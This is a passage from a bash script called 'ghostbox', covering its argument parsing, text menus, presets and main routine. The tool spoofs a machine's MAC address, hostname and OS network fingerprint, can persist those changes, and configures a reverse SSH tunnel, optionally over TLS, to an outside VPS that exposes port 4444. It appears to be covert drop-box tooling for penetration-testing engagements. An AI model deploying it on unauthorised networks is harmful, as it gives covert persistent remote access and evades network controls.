            --no-tunnel)   SETUP_SSH=N; shift ;;
            --stunnel)     STUNNEL=1; SETUP_SSH=Y; shift ;;
            --vps)         VPS_HOST=${2:?}; shift 2 ;;
            --vps-user)    VPS_USER=${2:?}; shift 2 ;;
            --vps-port)    VPS_PORT=${2:?}; shift 2 ;;
            --rport)       RPORT=${2:?}; shift 2 ;;
            --lport)       LPORT=${2:?}; shift 2 ;;
            --key)         SSH_KEY=${2:?}; shift 2 ;;
            --seed)        SEED=${2:?}; shift 2 ;;
            --engagement)  ENGAGEMENT=${2:?}; shift 2 ;;
            --no-persist)  PERSIST=0; shift ;;
            --dry-run)     DRY=1; shift ;;
            --force)       FORCE=1; shift ;;
            -y|--yes)      YES=1; shift ;;
            -q|--quiet)    QUIET=1; shift ;;
            -v|--verbose)  VERBOSE=1; shift ;;
            --json)        JSON=1; shift ;;
            *)             die_usage "unknown option: $1" ;;
        esac
    done
}

# ------------------------------------------------------------------- TUI ----
# Each action runs in a subshell so a die/exit returns to the menu instead of
# dropping the operator to a shell. Codes are interpreted for feedback.
menu_action() {
    local rc=0
    ( "$@" ) || rc=$?
    case $rc in
        0) ;;
        4)  note "engagement active - use the Layer option" ;;
        5)  warn "verify failed, see output above" ;;
        3)  warn "preflight failed, see output above" ;;
        *)  warn "action returned $rc" ;;
    esac
}

toggle_bit() { # varname
    local v=$1 cur=${!1}
    if [[ ${cur:-1} == 1 ]]; then printf -v "$v" '%s' 0; else printf -v "$v" '%s' 1; fi
}

toggle_yn() { # varname, default Y
    local v=$1 cur=${!1}
    case ${cur:-Y} in
        Y) printf -v "$v" '%s' N ;;
        *) printf -v "$v" '%s' Y ;;
    esac
}

show_settings() {
    local iface=${IFACE:-$(default_iface)}
    printf '\n--- settings ---\n'
    printf ' profile     : %s\n' "${PROFILE:-windows}"
    printf ' interface   : %s\n' "${iface:-none}"
    printf ' MAC         : %s\n' "${MAC:-<generate>}"
    printf ' hostname    : %s\n' "${HOST:-<auto>}"
    printf ' OUI         : %s\n' "${OUI:-<profile default>}"
    printf ' TTL         : %s   timestamps: %s\n' "${TTL_OVERRIDE:-<profile>}" "${TS_OVERRIDE:-<profile>}"
    printf ' backend     : %s\n' "${BACKEND:-auto}"
    printf ' identity    : %s\n' "$(yn "$IDENTITY")"
    printf ' LLDP        : %s\n' "$(yn "$LLDP")"
    printf ' DHCP        : %s\n' "$(yn "${SPOOF_DHCP:-Y}")"
    printf ' persist     : %s\n' "$(yn "$PERSIST")"
    printf ' bootcheck   : %s\n' "$(yn "$BOOTCHECK")"
    if [[ ${SETUP_SSH:-N} == Y ]]; then
        printf ' tunnel      : yes -> %s@%s:%s -R %s:%s%s\n' \
            "${VPS_USER:-?}" "${VPS_HOST:-?}" "${VPS_PORT:-?}" \
            "${RPORT:-?}" "${LPORT:-?}" "$( (( STUNNEL )) && printf ' (TLS)' || true)"
    else
        printf ' tunnel      : no\n'
    fi
    printf ' seed        : %s\n' "${SEED:-<random per box>}"
    printf ' engagement  : %s\n' "${ENGAGEMENT:-<none>}"
    printf ' profile now : %s\n' "${PROFILE:-windows}"
    printf -- '---------------\n'
}

tunnel_wizard() {
    printf '\n'
    [[ -n $VPS_HOST ]] || ask VPS_HOST "  VPS address: " ""
    [[ -n $VPS_HOST ]] || { warn "VPS address required"; return 1; }
    [[ -n $VPS_USER ]] || ask VPS_USER "  VPS user: " ""
    [[ -n $VPS_USER ]] || { warn "VPS user required"; return 1; }
    [[ -n $VPS_PORT ]] || ask VPS_PORT "  VPS SSH port [443]: " 443
    [[ -n $RPORT ]]    || ask RPORT    "  Remote port to expose [4444]: " 4444
    [[ -n $LPORT ]]    || ask LPORT    "  Local port to forward [4444]: " 4444
    [[ -n $SSH_KEY ]]  || ask SSH_KEY  "  SSH key [/root/.ssh/id_ed25519]: " /root/.ssh/id_ed25519
    valid_port "$VPS_PORT" || { warn "bad VPS port"; return 1; }
    valid_port "$RPORT"    || { warn "bad remote port"; return 1; }
    valid_port "$LPORT"    || { warn "bad local port"; return 1; }
    SETUP_SSH=Y
    local a
    ask a "  Wrap transport in TLS (needs VPS stunnel)? [y/N]: " N
    [[ ${a,,} == y* ]] && STUNNEL=1 || STUNNEL=0
    ok "tunnel configured: $VPS_USER@$VPS_HOST:$VPS_PORT -R $RPORT:$LPORT"
}

settings_menu() {
    while :; do
        show_settings
        cat <<'EOF'
  1) profile            10) toggle persist
  2) interface          11) toggle bootcheck
  3) MAC                12) tunnel wizard
  4) hostname           13) toggle stunnel
  5) OUI                14) seed
  6) TTL                15) engagement label
  7) timestamps         16) clear MAC/hostname (regenerate)
  8) backend            17) reset all to defaults
  9) toggle identity    0) back
EOF
        local c
        if ! IFS= read -rp "  Select: " c; then printf '\n'; exit 0; fi
        case $c in
            1) local p; ask p "  profile [windows/mac/linux/generic/custom]: " "${PROFILE:-windows}"
               [[ $p == macos ]] && p=mac
               if [[ $p == custom ]] || profile_get "$p" ttl >/dev/null 2>&1; then
                   PROFILE=$p; MAC=''; HOST=''; OUI=''; TTL_OVERRIDE=''; TS_OVERRIDE=''
               else warn "unknown profile: $p"; fi ;;
            2) local i; ask i "  interface: " "${IFACE:-$(default_iface)}"
               if valid_iface "$i"; then IFACE=$i; else warn "no such interface: $i"; fi ;;
            3) local m; ask m "  MAC (blank or 'random' to generate): " ""
               if [[ -z $m || ${m,,} == random ]]; then MAC=''; MAC_EXPLICIT=0
               elif valid_mac "$m"; then MAC=$m; MAC_EXPLICIT=1
               else warn "bad MAC: $m"; fi ;;
            4) local h; ask h "  hostname (blank for auto): " ""
               if [[ -z $h ]]; then HOST=''
               elif valid_hostname "$h"; then HOST=$h
               else warn "bad hostname: $h"; fi ;;
            5) local o; ask o "  OUI (blank for profile default): " "${OUI}"
               if [[ -z $o ]]; then OUI=''
               elif valid_oui "$o"; then OUI=$o
               else warn "bad OUI: $o"; fi ;;
            6) local t; ask t "  TTL (blank for profile default): " "${TTL_OVERRIDE}"
               if [[ -z $t ]]; then TTL_OVERRIDE=''
               elif [[ $t =~ ^[0-9]+$ ]] && (( t >= 1 && t <= 255 )); then TTL_OVERRIDE=$t
               else warn "bad TTL: $t"; fi ;;
            7) local s; ask s "  timestamps on/off (blank for profile default): " "${TS_OVERRIDE}"
               case ${s,,} in
                   '') TS_OVERRIDE='' ;;
                   on|1|yes) TS_OVERRIDE=on ;;
                   off|0|no) TS_OVERRIDE=off ;;
                   *) warn "bad value: $s" ;;
               esac ;;
            8) local b; ask b "  backend [auto/networkd/dhclient/dhcpcd/nm]: " "${BACKEND:-auto}"
               case $b in
                   auto|networkd|dhclient|dhcpcd|nm) BACKEND=$b ;;
                   *) warn "bad backend: $b" ;;
               esac ;;
            9)  toggle_bit IDENTITY ;;
            10) toggle_bit PERSIST ;;
            11) toggle_bit BOOTCHECK ;;
            12) tunnel_wizard || true ;;
            13) toggle_bit STUNNEL ;;
            14) local sd; ask sd "  seed (blank = random per box): " "${SEED}"
                if [[ -z $sd ]]; then SEED=''
                elif [[ $sd =~ ^[0-9]+$ ]]; then SEED=$sd
                else warn "seed must be numeric"; fi ;;
            15) local e; ask e "  engagement label: " "${ENGAGEMENT}"
                if [[ -z $e ]]; then ENGAGEMENT=''
                elif valid_label "$e"; then ENGAGEMENT=$e
                else warn "bad label: $e"; fi ;;
            16) MAC=''; MAC_EXPLICIT=0; HOST=''; ok "MAC and hostname will regenerate" ;;
            17) PROFILE=''; IFACE=''; MAC=''; MAC_EXPLICIT=0; HOST=''; OUI=''
                TTL_OVERRIDE=''; TS_OVERRIDE=''; BACKEND=''; SEED=''; ENGAGEMENT=''
                IDENTITY=1; LLDP=1; SPOOF_DHCP=''; PERSIST=1; BOOTCHECK=0
                SETUP_SSH=''; STUNNEL=0; VPS_HOST=''; VPS_USER=''; VPS_PORT=''
                RPORT=''; LPORT=''; SSH_KEY=''
                ok "settings reset to defaults" ;;
            0) return 0 ;;
            *) warn "invalid option" ;;
        esac
    done
}

preset_menu() {
    while :; do
        printf '\n--- presets ---\n'
        local names; names=$(ls -1 "$PRESET_DIR" 2>/dev/null | sed 's/\.env$//' || true)
        if [[ -n $names ]]; then printf '%s\n' "$names" | sed 's/^/  /'
        else printf '  (none)\n'; fi
        cat <<'EOF'
  1) apply a preset      4) show a preset
  2) save current as     5) delete a preset
  3) list                0) back
EOF
        local c n
        if ! IFS= read -rp "  Select: " c; then printf '\n'; exit 0; fi
        case $c in
            1) ask n "  preset name: " ""
               [[ -n $n ]] || continue
               if [[ -f $(preset_path "$n") ]]; then
                   menu_action load_and_apply "$n"
               else warn "no such preset: $n"; fi ;;
            2) ask n "  new preset name: " ""
               [[ -n $n ]] || continue
               menu_action cmd_preset save "$n" ;;
            3) [[ -n $names ]] && printf '%s\n' "$names" || printf '  (none)\n' ;;
            4) ask n "  preset name: " ""; [[ -n $n ]] && cmd_preset show "$n" ;;
            5) ask n "  preset name: " ""; [[ -n $n ]] && menu_action cmd_preset delete "$n" ;;
            0) return 0 ;;
            *) warn "invalid option" ;;
        esac
    done
}

load_and_apply() {
    load_preset "$1"
    run_apply
}

menu() {
    MENU_MODE=1
    while :; do
        printf '\n'
        show_settings
        cat <<'EOF'
  1) apply with current settings
  2) preview only (dry run)
  3) presets
  4) settings
  5) preflight check
  6) status
  7) verify
  8) revert active engagement
  9) change MAC only
  10) change hostname only
  11) list profiles
  12) history
  0) quit
EOF
        local c
        if ! IFS= read -rp "  Select: " c; then printf '\n'; exit 0; fi
        case $c in
            1) DRY=0; menu_action run_apply ;;
            2) DRY=1; menu_action run_apply; DRY=0 ;;
            3) preset_menu ;;
            4) settings_menu ;;
            5) menu_action do_check ;;
            6) menu_action do_status ;;
            7) menu_action do_verify ;;
            8) menu_action do_revert ;;
            9) IFACE=${IFACE:-$(default_iface)}
               local m; ask m "  new MAC or 'random': " random
               [[ ${m,,} == random ]] && m=$(random_la_mac)
               if valid_mac "$m"; then
                   MAC=$m; MAC_EXPLICIT=1
                   menu_action quick_mac
               else warn "bad MAC: $m"; fi ;;
            10) local h; ask h "  new hostname: " "host-$RANDOM"
                if valid_hostname "$h"; then HOST=$h; menu_action quick_host
                else warn "bad hostname: $h"; fi ;;
            11) profile_list ;;
            12) do_history ;;
            0) say "Bye."; exit 0 ;;
            *) warn "invalid option" ;;
        esac
    done
}

quick_mac() {
    resolve_backend
    open_engagement || return 1
    capture_originals
    apply_mac "$MAC" || true
    renew_lease "$IFACE"
}

quick_host() {
    open_engagement || return 1
    capture_originals
    apply_hostname "$HOST" || true
}

# ------------------------------------------------------------------ main ----
main() {
    parse_args "$@"
    [[ $CMD == status ]] && { do_status; exit 0; }
    [[ $CMD == profiles ]] && { profile_list; exit 0; }

    require_root
    need ip; need systemctl

    if need flock; then
        exec 9>"$LOCK_FILE"
        flock -n 9 || die "another ghostbox instance running"
    fi
    : >>"$LOG_FILE"; chmod 0640 "$LOG_FILE"
    seed_rng

    case $CMD in
        check)   do_check ;;
        verify)  do_verify ;;
        revert)  do_revert ;;
        history) do_history ;;
        apply)   run_apply ;;
        menu)    menu ;;
    esac
}

main "$@"